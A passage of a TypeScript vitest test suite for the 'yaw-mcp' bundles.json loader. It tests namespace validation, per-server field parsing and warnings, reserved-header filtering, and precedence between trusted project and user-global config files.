import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  unlinkSync,
  utimesSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, sep } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { IMPORT_USAGE } from "../import-cmd.js";
import {
  BUNDLES_FILENAME,
  BUNDLES_LOCK_NAME,
  BUNDLES_LOCK_WAIT_MS,
  bundlesSignature,
  isUserGlobalBundlesPath,
  jsonErrorLocation,
  loadLocalBundles,
  localBundlesPath,
  NAMESPACE_RE,
  ProjectRegrantError,
  previewUpsertUserBundle,
  probeProjectTrust,
  projectFileIsHonoured,
  removeUserBundle,
  updateGitPin,
  upsertUserBundle,
} from "../local-bundles.js";
import { ALLOW_UNOWNED_ENV, CONFIG_DIRNAME } from "../paths.js";
// The consent gate itself is covered in trust.test.ts; here it only has to be
// SATISFIED, so the project-precedence cases keep testing precedence.
import { grantTrust, trustStorePath } from "../trust.js";
import { symlinksAvailable } from "./symlinks.js";

/** Whether THIS runner turns the clone-surviving ENOTDIR shape into an errno
 *  the loader reads as unreadable. Staged for real, in a temp dir of its own,
 *  and probed ONCE at module load. `symlinksAvailable` alone is not enough to
 *  gate on: Windows resolves `link -> ./file/child` to ENOENT where Linux/macOS
 *  raise ENOTDIR, and ENOENT is the one errno the loader reads as "absent" --
 *  so a symlink-capable Windows box would FAIL this case rather than skip it.
 *  Probing the errno itself makes the case skip exactly where it cannot hold. */
function enotdirShapeIsUnreadable(): boolean {
  if (!symlinksAvailable()) return false;
  const dir = mkdtempSync(join(tmpdir(), "yaw-mcp-enotdir-probe-"));
  try {
    writeFileSync(join(dir, "notadir"), "not a directory");
    const link = join(dir, "link.json");
    symlinkSync(join("notadir", "child.json"), link, "file");
    try {
      readFileSync(link);
      return false;
    } catch (err) {
      return (err as NodeJS.ErrnoException).code !== "ENOENT";
    }
  } catch {
    return false;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

// The unreadable-project-file shapes this module discriminates (ELOOP, EISDIR,
// ENOTDIR, EACCES) are all attacker-controlled ERRNOS, and the code's job is to
// tell them apart from ENOENT -- not to produce them (EISDIR counts as
// unreadable too, with its own message). EACCES needs POSIX (Windows has no
// chmod 000) and the symlink shapes need a runner that can make links at all
// (see symlinksAvailable), so the errno is injected at the readFile boundary
// instead and the discrimination is asserted everywhere. One of those shapes
// -- a symlink whose target walks THROUGH a regular file, which reads ENOTDIR
// -- is also staged on disk below, because it survives `git clone` and so is
// the one an unapproved repo can still aim at the gate. Reads of every other
// path pass straight through.
const { readFileErrors, afterFirstRead } = vi.hoisted(() => ({
  readFileErrors: new Map<string, string>(),
  afterFirstRead: new Map<string, () => void>(),
}));

vi.mock("node:fs/promises", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:fs/promises")>();
  const readFile = ((target: unknown, ...rest: unknown[]) => {
    const code = typeof target === "string" ? readFileErrors.get(target) : undefined;
    if (code !== undefined) {
      const err: NodeJS.ErrnoException = new Error(`${code}: injected read failure, open '${String(target)}'`);
      err.code = code;
      return Promise.reject(err);
    }
    const result = (actual.readFile as (...a: unknown[]) => unknown)(target, ...rest);
    const swap = typeof target === "string" ? afterFirstRead.get(target) : undefined;
    if (swap === undefined) return result;
    // One-shot, and only once the read has its bytes: the file changes BETWEEN
    // two reads of it, the way a concurrent non-yaw-mcp writer would change it.
    afterFirstRead.delete(target as string);
    return (result as Promise<unknown>).then((bytes) => {
      swap();
      return bytes;
    });
  }) as unknown as typeof actual.readFile;
  return { ...actual, readFile };
});

/** Make every read of `path` fail with `code`, the way a hostile repo shape
 *  (or a lock) makes it fail for real. */
function failReadsOf(path: string, code: string): void {
  readFileErrors.set(path, code);
}

let synthHome: string;
let synthCwd: string;

beforeEach(() => {
  // realpathSync the root: the SUT resolves paths physically (trust grants are
  // keyed on the real path, and the injected readFile errnos are keyed on the
  // path the SUT actually opens), so on a platform where tmpdir() is a symlink
  // (macOS /var -> /private/var) a raw mkdtemp path silently misses every one
  // of them. Same convention as config-loader.test.ts / paths.test.ts.
  synthHome = realpathSync(mkdtempSync(join(tmpdir(), "yaw-mcp-bundles-")));
  // synthCwd lives INSIDE synthHome so findProjectConfigDir's walk-up stops at
  // the synthetic home boundary and never reaches the real ~/.yaw-mcp/ on the
  // developer's machine -- matching the isolation pattern in config-loader.test.ts.
  synthCwd = mkdtempSync(join(synthHome, "cwd-"));
});

afterEach(() => {
  rmSync(synthHome, { recursive: true, force: true });
  readFileErrors.clear();
  afterFirstRead.clear();
  vi.restoreAllMocks();
});

function writeBundles(dir: string, content: unknown) {
  mkdirSync(join(dir, CONFIG_DIRNAME), { recursive: true });
  writeFileSync(localBundlesPath(join(dir, CONFIG_DIRNAME)), JSON.stringify(content));
}

/** Path keys are built with join(), never POSIX literals: the SUT routes
 *  through path.join, which yields backslashes on the Windows runner. */
function projectBundlesPath(dir: string): string {
  return localBundlesPath(join(dir, CONFIG_DIRNAME));
}

/** Approve a project bundles.json exactly the way `yaw-mcp trust` does --
 *  pinned to the bytes currently on disk. Tests that are about PRECEDENCE
 *  (project wins over global) rather than CONSENT call this so they exercise
 *  the approved path; the consent tests below deliberately do not. */
async function trustProject(dir: string): Promise<void> {
  const path = projectBundlesPath(dir);
  await grantTrust(path, readFileSync(path), { home: synthHome });
}

/** Write a project bundles.json AND approve it. */
async function writeTrustedProjectBundles(dir: string, content: unknown): Promise<void> {
  writeBundles(dir, content);
  await trustProject(dir);
}

describe("localBundlesPath", () => {
  it("joins dir with the canonical filename", () => {
    expect(localBundlesPath("/some/dir")).toBe(join("/some/dir", BUNDLES_FILENAME));
  });
});

describe("isUserGlobalBundlesPath", () => {
  // The one answer status (config scope) and doctor (vault, git sections)
  // share. status compared byte-exact and doctor resolved and case-folded, so
  // a loader that returned the path in another spelling would have flipped
  // status to "project" while doctor still said user-global.
  const home = join(tmpdir(), "yaw-mcp-global-home");
  const globalPath = localBundlesPath(join(home, CONFIG_DIRNAME));

  it("is true for the user-global file, in any spelling that resolves to it", () => {
    expect(isUserGlobalBundlesPath(globalPath, home)).toBe(true);
    // Built by CONCATENATION, not join: path.join collapses `.` and `..`
    // segments itself, so a join-built "other spelling" is byte-identical to
    // globalPath and only re-tests `p === p`. These are distinct strings that
    // only resolve() can fold, which is what the predicate promises.
    const dot = `${home}${sep}${CONFIG_DIRNAME}${sep}.${sep}${BUNDLES_FILENAME}`;
    const dotdot = `${home}${sep}sub${sep}..${sep}${CONFIG_DIRNAME}${sep}${BUNDLES_FILENAME}`;
    expect(dot).not.toBe(globalPath);
    expect(dotdot).not.toBe(globalPath);
    expect(isUserGlobalBundlesPath(dot, home)).toBe(true);
    expect(isUserGlobalBundlesPath(dotdot, home)).toBe(true);
  });

  it.runIf(process.platform === "win32" || process.platform === "darwin")(
    "folds case where the filesystem does",
    () => {
      expect(isUserGlobalBundlesPath(globalPath.toUpperCase(), home)).toBe(true);
    },
  );

  it("is false for a project file", () => {
    expect(isUserGlobalBundlesPath(localBundlesPath(join(home, "repo", CONFIG_DIRNAME)), home)).toBe(false);
  });
});

// NAMESPACE_RE is defined and exported here and gates every entry that
// validateEntry admits from bundles.json. These cases used to live in
// config.test.ts (the remote-config fetcher was the other consumer); they
// moved with the deletion of that module so the regex keeps its coverage.
describe("namespace validation regex", () => {
  it("accepts valid namespaces", () => {
    expect(NAMESPACE_RE.test("gh")).toBe(true);
    expect(NAMESPACE_RE.test("slack")).toBe(true);
    expect(NAMESPACE_RE.test("my_server_1")).toBe(true);
    expect(NAMESPACE_RE.test("a")).toBe(true);
  });

  it("rejects namespaces starting with number", () => {
    expect(NAMESPACE_RE.test("1server")).toBe(false);
  });

  it("rejects namespaces starting with underscore", () => {
    expect(NAMESPACE_RE.test("_server")).toBe(false);
  });

  it("rejects namespaces with uppercase", () => {
    expect(NAMESPACE_RE.test("GitHub")).toBe(false);
  });

  it("rejects namespaces with special characters", () => {
    expect(NAMESPACE_RE.test("my-server")).toBe(false);
    expect(NAMESPACE_RE.test("my.server")).toBe(false);
    expect(NAMESPACE_RE.test("my/server")).toBe(false);
  });

  it("rejects empty string", () => {
    expect(NAMESPACE_RE.test("")).toBe(false);
  });

  it("rejects namespaces longer than 30 chars", () => {
    expect(NAMESPACE_RE.test("a".repeat(31))).toBe(false);
  });

  it("accepts exactly 30 chars", () => {
    expect(NAMESPACE_RE.test("a".repeat(30))).toBe(true);
  });
});

describe("loadLocalBundles", () => {
  it("returns null config when neither user-global nor project file exists", async () => {
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config).toBeNull();
    expect(r.path).toBeNull();
    expect(r.warnings).toEqual([]);
  });

  it("loads from user-global ~/.yaw-mcp/bundles.json and synthesizes id when entry omits it", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "github", name: "GitHub", command: "npx", args: ["-y", "@modelcontextprotocol/server-github"] },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers).toHaveLength(1);
    expect(r.config?.servers[0]).toMatchObject({
      id: "local-github",
      namespace: "github",
      name: "GitHub",
      type: "local",
      command: "npx",
      isActive: true,
    });
  });

  it("propagates a per-server runtime override from bundles.json", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "fetch", name: "Fetch", command: "node", args: ["/srv/fetch/dist/index.js"], runtime: "oam" },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].runtime).toBe("oam");
  });

  it("drops an invalid runtime value (only oam/node are accepted)", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "fetch", name: "Fetch", command: "node", args: ["/x"], runtime: "wasm" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].runtime).toBeUndefined();
  });

  it("propagates a per-server complianceGrade from bundles.json", async () => {
    // Same whitelist trap as runtime and connectTimeoutMs, and this one
    // disabled a security-shaped feature rather than a tuning knob. grades.json
    // (written only by `yaw-mcp audit`, one server at a time, by hand) was the
    // sole supplier of a grade, so on a fresh install every server was ungraded
    // -- and ungraded always passes, which made YAW_MCP_MIN_COMPLIANCE gate
    // nothing at all. `yaw-mcp add` now records the catalog's published grade,
    // which only reaches the gate if this field survives the load.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "graded", name: "Graded", command: "npx", args: ["-y", "g-mcp"], complianceGrade: "B" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].complianceGrade).toBe("B");
  });

  it("uppercases a lowercase grade so it cannot rank differently", async () => {
    // The grades cache uppercases on read; a config grade that did not would
    // sort as unrecognized and silently stop gating.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "graded", name: "Graded", command: "npx", args: ["-y", "g-mcp"], complianceGrade: "c" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].complianceGrade).toBe("C");
  });

  it("passes an UNRECOGNIZED grade through rather than narrowing to A-F", async () => {
    // Deliberate. compliance.ts three-way classifies a grade -- graded,
    // ungraded, unrecognized -- and treats the third as a sign of
    // misconfiguration or tampering, NOT as a synonym for ungraded. Narrowing
    // here would make that arm unreachable from the one file a user hand-edits,
    // which is exactly where a garbled letter is worth reporting.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "weird", name: "Weird", command: "npx", args: ["-y", "w-mcp"], complianceGrade: "ZZZ" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].complianceGrade).toBe("ZZZ");
  });

  it("treats a blank or non-string grade as absent", async () => {
    for (const bad of ["", "   ", 42, null, {}]) {
      writeBundles(synthHome, {
        version: 1,
        servers: [{ namespace: "blank", name: "Blank", command: "npx", args: ["-y", "b-mcp"], complianceGrade: bad }],
      });
      const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
      expect(r.config?.servers[0].complianceGrade, JSON.stringify(bad)).toBeUndefined();
    }
  });

  it("propagates a per-server connectTimeoutMs from bundles.json", async () => {
    // validateEntry returns a fixed whitelist, so a field missing from it is
    // dropped at load. bundles.json is the only server source, and nothing else
    // injects this one -- so without it in the whitelist the knob
    // connectToUpstream reads is unreachable and a slow server keeps failing
    // the handshake at the default ceiling with no sign the setting was ignored.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "slow", name: "Slow", command: "npx", args: ["-y", "slow-mcp"], connectTimeoutMs: 60000 }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].connectTimeoutMs).toBe(60000);
  });

  it("infers type remote for a command-less url entry that omits the field", async () => {
    // The two readers used to disagree about this exact entry: isRemoteEntry
    // called it remote via its url fallback, so doctor reported its headers as
    // a vault credential, while upstream.ts refused it with "command is
    // required for local servers" and never sent them. Deciding it here means
    // there is one answer before any reader sees the config.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "notype",
          name: "NoType",
          url: "https://mcp.example.test/mcp",
          headers: { Authorization: "Bearer ${secret:tok}" },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("remote");
    expect(r.config?.servers[0].headers).toEqual({ Authorization: "Bearer ${secret:tok}" });
  });

  it("leaves a url+command entry local, because that shape is genuinely ambiguous", async () => {
    // Inferring here would silently pick a transport for the user. An explicit
    // `type` is the only honest resolution, so the default stands and the
    // connector's own error is what they see.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "both", name: "Both", command: "npx", args: ["-y", "x"], url: "https://x.test/mcp" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("local");
  });

  it("treats a BLANK command as no command, matching isRemoteEntry", async () => {
    // `typeof "" === "string"`, so a typeof-only guard let this fall back to
    // "local" here while isRemoteEntry called it remote via `!entry.command`
    // -- reopening the same reader disagreement the inference exists to close,
    // on the shape a hand-edit most plausibly produces: clearing the field
    // rather than deleting the key.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "blank",
          name: "Blank",
          command: "   ",
          url: "https://x.test/mcp",
          headers: { Authorization: "Bearer ${secret:tok}" },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("remote");
  });

  it("treats an unrecognised type (VS Code's 'http') as unset for the inference, and warns", async () => {
    // Inferring only on an ABSENT key loaded this as "local" while
    // isRemoteEntry called it remote -- the disagreement, with no warning.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "vsc", name: "VSC", type: "http", url: "https://x.test/mcp" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("remote");
    expect(r.warnings.some((w) => w.includes('invalid type "http"') && w.includes('"vsc"'))).toBe(true);
  });

  it("an explicit type wins over the inference", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "forced", name: "Forced", type: "local", url: "https://x.test/mcp" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("local");
  });

  it("propagates a remote server's headers from bundles.json", async () => {
    // Same fixed-whitelist trap as connectTimeoutMs above: a field missing
    // from validateEntry's return is dropped at load, and bundles.json is the
    // only server source. Without this line the credential never reaches the
    // transport and the remote keeps answering 401 with nothing saying why.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "linear",
          name: "Linear",
          type: "remote",
          url: "https://mcp.linear.app/mcp",
          headers: { Authorization: "Bearer ${secret:linear}", "X-Tenant": "acme" },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toEqual({
      Authorization: "Bearer ${secret:linear}",
      "X-Tenant": "acme",
    });
  });

  it("warns on and drops a blank or non-string header value", async () => {
    // Blank headers are dropped for a DIFFERENT reason than blank env values.
    // An env "" is `add`'s marker for "required, nothing stored, comes from
    // the shell", and loading it would clobber the inherited value. A header
    // has no ambient fallback at all, so a blank one just claims a credential
    // is configured while sending nothing -- and unlike env it warns, because
    // this field exists to fix an auth failure the user is already staring at.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "api",
          name: "Api",
          type: "remote",
          url: "https://example.test/mcp",
          // A blank NAME and a value with meaningful surrounding whitespace
          // ride along here: the name is trimmed and an empty one dropped,
          // while the VALUE keeps its own spaces, because a header value can
          // legitimately contain them. Only the name is trimmed.
          headers: { Authorization: "   ", "X-Num": 42, "  ": "v", "X-Real": " keep " },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toEqual({ "X-Real": " keep " });
    expect(r.warnings.some((w) => w.includes('ignoring header "Authorization" on "api" (empty value)'))).toBe(true);
    expect(r.warnings.some((w) => w.includes('ignoring header "X-Num" on "api" (expected a string value)'))).toBe(true);
  });

  it("warns on and drops a header name outside the RFC 7230 token charset", async () => {
    // Validated at LOAD rather than left to the transport: a bad name reaching
    // `new Headers()` throws a TypeError that quotes the offending VALUE,
    // which here is the credential. Rejecting the name here keeps the secret
    // out of every error path.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "api",
          name: "Api",
          type: "remote",
          url: "https://example.test/mcp",
          headers: { "Bad Name": "x", "Also:Bad": "y", "Good-Name": "z" },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toEqual({ "Good-Name": "z" });
    expect(
      r.warnings.some((w) => w.includes('ignoring header "Bad Name" on "api" (not a valid HTTP header name)')),
    ).toBe(true);
    expect(
      r.warnings.some((w) => w.includes('ignoring header "Also:Bad" on "api" (not a valid HTTP header name)')),
    ).toBe(true);
  });

  it("warns on and drops the two header names the MCP transport owns, case-insensitively", async () => {
    // Not a preference -- silent corruption. The SDK merges caller headers
    // LAST into `new Headers({ ...transportHeaders, ...callerHeaders })`, and
    // Headers COMBINES a case-differing duplicate rather than replacing it:
    // `new Headers({"mcp-session-id":"a","Mcp-Session-Id":"b"}).get("mcp-session-id")`
    // reads back as "a, b". A user header under any casing of these names
    // therefore corrupts the session id AFTER a successful initialize, and
    // every later request fails against a URL that just worked. The mixed-case
    // spellings below are the point of the case-insensitive check.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        {
          namespace: "api",
          name: "Api",
          type: "remote",
          url: "https://example.test/mcp",
          headers: { "Mcp-Session-Id": "hijack", "MCP-PROTOCOL-VERSION": "0", Authorization: "keep" },
        },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toEqual({ Authorization: "keep" });
    expect(
      r.warnings.some((w) =>
        w.includes('ignoring header "Mcp-Session-Id" on "api" (reserved -- the MCP transport sets it)'),
      ),
    ).toBe(true);
    expect(
      r.warnings.some((w) =>
        w.includes('ignoring header "MCP-PROTOCOL-VERSION" on "api" (reserved -- the MCP transport sets it)'),
      ),
    ).toBe(true);
  });

  it("warns on and drops a non-object headers field", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "a", name: "A", type: "remote", url: "https://a.test/mcp", headers: "Bearer x" },
        { namespace: "b", name: "B", type: "remote", url: "https://b.test/mcp", headers: ["Bearer x"] },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toBeUndefined();
    expect(r.config?.servers[1].headers).toBeUndefined();
    expect(r.warnings.filter((w) => w.includes("expected an object of string values")).length).toBe(2);
  });

  it("leaves headers absent, and silent, on an entry that does not set them", async () => {
    // Only a PRESENT key warns. Absent is the normal case for nearly every
    // entry (and for every local one) and must stay quiet.
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "fetch", name: "Fetch", command: "node", args: ["/x"] }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].headers).toBeUndefined();
    expect(r.warnings.some((w) => w.includes("header"))).toBe(false);
  });

  it("warns on and drops a non-positive or non-numeric connectTimeoutMs", async () => {
    // upstream ignores anything <= 0 and falls back to its default; dropping the
    // value here keeps a typo from reading as configured downstream (doctor, and
    // anything else reading the loaded config).
    //
    // Dropping SILENTLY was the bug. This is the one field whose whole purpose
    // is to change a failure the user is already looking at: they read the
    // MCP_CONNECT_TIMEOUT help ("a server's own connectTimeoutMs always wins"),
    // write `"60000"` with the quotes, and keep getting the same handshake
    // timeout at the same ceiling with nothing anywhere saying the setting was
    // thrown away. The warning has to name the namespace AND the rejected value
    // -- "some server has a bad timeout" does not find the typo in a 20-server
    // file.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "zero", name: "Zero", command: "npx", args: ["-y", "a"], connectTimeoutMs: 0 },
        { namespace: "neg", name: "Neg", command: "npx", args: ["-y", "b"], connectTimeoutMs: -5 },
        { namespace: "str", name: "Str", command: "npx", args: ["-y", "c"], connectTimeoutMs: "60000" },
        { namespace: "nul", name: "Nul", command: "npx", args: ["-y", "d"], connectTimeoutMs: null },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers.map((s) => s.connectTimeoutMs)).toEqual([undefined, undefined, undefined, undefined]);
    // One per offending entry, each naming its own namespace and value -- every
    // CLI entry point prints these as `warning: ...`.
    const timeoutWarnings = r.warnings.filter((w) => w.includes("connectTimeoutMs"));
    expect(timeoutWarnings).toHaveLength(4);
    expect(timeoutWarnings[0]).toContain('"zero"');
    expect(timeoutWarnings[0]).toContain("0");
    expect(timeoutWarnings[2]).toContain('"str"');
    // The quotes are the whole point of this one: `"60000"` and `60000` read
    // identically without them, so the user cannot see what is wrong.
    expect(timeoutWarnings[2]).toContain('"60000"');
    expect(timeoutWarnings[3]).toContain("null");
  });

  it("stays silent about connectTimeoutMs when the key is absent or valid", async () => {
    // The normal case for nearly every entry there has ever been. A warning
    // here would fire on every yaw-mcp invocation for a config with nothing
    // wrong with it, which is how a diagnostics channel stops being read.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "plain", name: "Plain", command: "npx", args: ["-y", "a"] },
        { namespace: "set", name: "Set", command: "npx", args: ["-y", "b"], connectTimeoutMs: 60000 },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.warnings.filter((w) => w.includes("connectTimeoutMs"))).toEqual([]);
  });

  it("carries a per-server pinned flag from bundles.json", async () => {
    // Same fixed-whitelist trap as runtime and connectTimeoutMs: the return of
    // validateEntry is a closed list, so a field missing from it is DROPPED and
    // never reaches the reaper. Without this the pin is a no-op that `list` and
    // `set` both keep reporting as configured.
    //
    // Only `true` pins. `false` is the DEFAULT spelled out, so it must land as
    // undefined rather than as a stored false -- every reader tests the flag as
    // a boolean, and keeping an explicit false would make the two spellings of
    // "unpinned" differ on disk for no behavioural difference.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "pin", name: "Pin", command: "npx", args: ["-y", "a"], pinned: true },
        { namespace: "unpin", name: "Unpin", command: "npx", args: ["-y", "b"], pinned: false },
        { namespace: "absent", name: "Absent", command: "npx", args: ["-y", "c"] },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers.map((s) => s.pinned)).toEqual([true, undefined, undefined]);
    expect(r.warnings.filter((w) => w.includes("pinned"))).toEqual([]);
  });

  it("warns on and drops a non-boolean pinned", async () => {
    // WARNS rather than dropping in silence, for connectTimeoutMs's reason
    // rather than runtime's: a pin exists to stop a reap the user is already
    // watching happen, so `"pinned": "true"` with the quotes leaves the same
    // server being unloaded every few minutes with nothing anywhere saying the
    // setting was thrown away. The warning names the namespace AND quotes the
    // rejected value -- unquoted, `"true"` and `true` read identically.
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "str", name: "Str", command: "npx", args: ["-y", "a"], pinned: "true" },
        { namespace: "num", name: "Num", command: "npx", args: ["-y", "b"], pinned: 1 },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers.map((s) => s.pinned)).toEqual([undefined, undefined]);
    const pinWarnings = r.warnings.filter((w) => w.includes("pinned"));
    expect(pinWarnings).toHaveLength(2);
    expect(pinWarnings[0]).toContain('"str"');
    expect(pinWarnings[0]).toContain('"true"');
    expect(pinWarnings[1]).toContain("1");
  });

  it("surfaces a top-level defaultRuntime", async () => {
    writeBundles(synthHome, {
      version: 1,
      defaultRuntime: "oam",
      servers: [{ namespace: "fetch", name: "Fetch", command: "npx", args: ["-y", "@yawlabs/fetch-mcp"] }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.defaultRuntime).toBe("oam");
    // The knob is config-level, not per-server: the entry itself stays unset.
    expect(r.config?.servers[0].runtime).toBeUndefined();
  });

  it("warns on and drops an invalid top-level defaultRuntime", async () => {
    writeBundles(synthHome, { version: 1, defaultRuntime: "wasm", servers: [] });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.defaultRuntime).toBeUndefined();
    expect(r.warnings.some((w) => w.includes("defaultRuntime"))).toBe(true);
  });

  it("leaves defaultRuntime undefined when the file doesn't set it", async () => {
    writeBundles(synthHome, { version: 1, servers: [] });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.defaultRuntime).toBeUndefined();
  });

  it("falls back to user-global defaultRuntime when the winning project file doesn't set it", async () => {
    writeBundles(synthHome, { version: 1, defaultRuntime: "oam", servers: [] });
    await writeTrustedProjectBundles(synthCwd, { version: 1, servers: [] });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    // Servers follow winner-takes-all (project), but defaultRuntime is a
    // MACHINE-level knob: a committed team bundles.json that doesn't mention
    // it must not silently turn it off. See LoadLocalBundlesResult.
    expect(r.defaultRuntime).toBe("oam");
    expect(r.defaultRuntimePath).toBe(localBundlesPath(join(synthHome, CONFIG_DIRNAME)));
    // The server list itself still comes from the project file.
    expect(r.path).toBe(localBundlesPath(join(synthCwd, CONFIG_DIRNAME)));
  });

  it("project defaultRuntime wins over user-global when both are set", async () => {
    writeBundles(synthHome, { version: 1, defaultRuntime: "oam", servers: [] });
    await writeTrustedProjectBundles(synthCwd, { version: 1, defaultRuntime: "node", servers: [] });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.defaultRuntime).toBe("node");
    expect(r.defaultRuntimePath).toBe(localBundlesPath(join(synthCwd, CONFIG_DIRNAME)));
  });

  it("loads from an APPROVED project-local <cwd>/.yaw-mcp/bundles.json", async () => {
    await writeTrustedProjectBundles(synthCwd, {
      version: 1,
      servers: [{ namespace: "slack", name: "Slack", command: "uvx", args: ["mcp-server-slack"] }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers).toHaveLength(1);
    expect(r.config?.servers[0].namespace).toBe("slack");
  });

  it("an APPROVED project-local file wins entirely over user-global (no merge)", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [{ namespace: "github", name: "GitHub-Global", command: "npx" }],
    });
    await writeTrustedProjectBundles(synthCwd, {
      version: 1,
      servers: [{ namespace: "slack", name: "Slack-Project", command: "uvx" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers).toHaveLength(1);
    expect(r.config?.servers[0].namespace).toBe("slack");
    expect(r.config?.servers[0].name).toBe("Slack-Project");
  });

  it("skips entries with missing or invalid namespace", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "github", name: "GitHub", command: "npx" },
        { name: "no-namespace", command: "npx" },
        { namespace: "BAD-CASE", name: "bad case", command: "npx" },
        { namespace: "999starts-with-digit", name: "bad", command: "npx" },
        { namespace: "ok_under_30_chars_allowed", name: "ok", command: "npx" },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers.map((s) => s.namespace)).toEqual(["github", "ok_under_30_chars_allowed"]);
    expect(r.warnings.length).toBe(3);
  });

  it("preserves explicit id when present", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [{ id: "my-custom-id", namespace: "linear", name: "Linear", command: "npx" }],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].id).toBe("my-custom-id");
  });

  it("defaults type to 'local' but accepts explicit 'remote'", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "a", name: "A", command: "npx" },
        { namespace: "b", name: "B", type: "remote", url: "https://example.com/mcp" },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
    expect(r.config?.servers[0].type).toBe("local");
    expect(r.config?.servers[1].type).toBe("remote");
  });

  it("defaults isActive=true; explicit false respected", async () => {
    writeBundles(synthHome, {
      version: 1,
      servers: [
        { namespace: "a", name: "A", command: "npx" },
        { namespace: "b", name: "B", command: "npx", isActive: false },
      ],
    });
    const r = await loadLocalBundles({ env: {}, home: synthHome, cwd: synthCwd });
